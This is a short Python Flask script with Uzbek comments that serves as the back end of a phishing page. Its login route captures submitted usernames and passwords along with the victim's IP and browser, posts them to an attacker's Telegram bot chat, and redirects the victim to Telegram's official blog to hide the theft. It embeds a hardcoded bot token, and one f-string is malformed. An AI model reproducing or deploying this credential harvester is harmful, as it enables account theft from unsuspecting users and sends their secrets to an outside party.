import requests
from flask import Flask, request, redirect

app = Flask(__name__)

# --- SOZLAMALAR ---
telegram_bot_token = "8656922647:AAFGfYQDreCRA6NaXY-opcNfK1bj_A2WyZs"
admin_chat_id = "SIZNING_ID_RAQAMINGIZ"

@app.route('/login', methods=['POST'])
def login():
    # Ma'lumotlarni qabul qilish
    user_login = request.form.get('login', 'Noma\'lum')
    user_pass = request.form.get('password', 'Noma\'lum')
    
    # Texnik ma'lumotlar
    ip = request.remote_addr
    browser = request.headers.get('User-Agent')
    
    # Xabarni formatlash
    text = (
        "🔔 Yangi ma'lumot keldi!\n\n"
        f"👤 Login: {user_login}\n"
        f"🔑 Parol: {user_pass}\n\n"
        f"📍 IP: {ip}\n"
        f"📱 Qurilma: {browser}"
    )

    # Telegramga yuborish
    url = f"https://api.telegram.org/bot{8656922647:AAFGfYQDreCRA6NaXY-opcNfK1bj_A2WyZs}/sendMessage"
    payload = {
        'chat_id': admin_chat_id,
        'text': text,
        'parse_mode': 'Markdown'
    }
    
    try:
        requests.post(url, data=payload)
    except:
        pass

    # Rasmiy saytga yo'naltirish
    return redirect("https://telegram.org/blog")

if __name__ == "__main__":
    app.run(debug=True)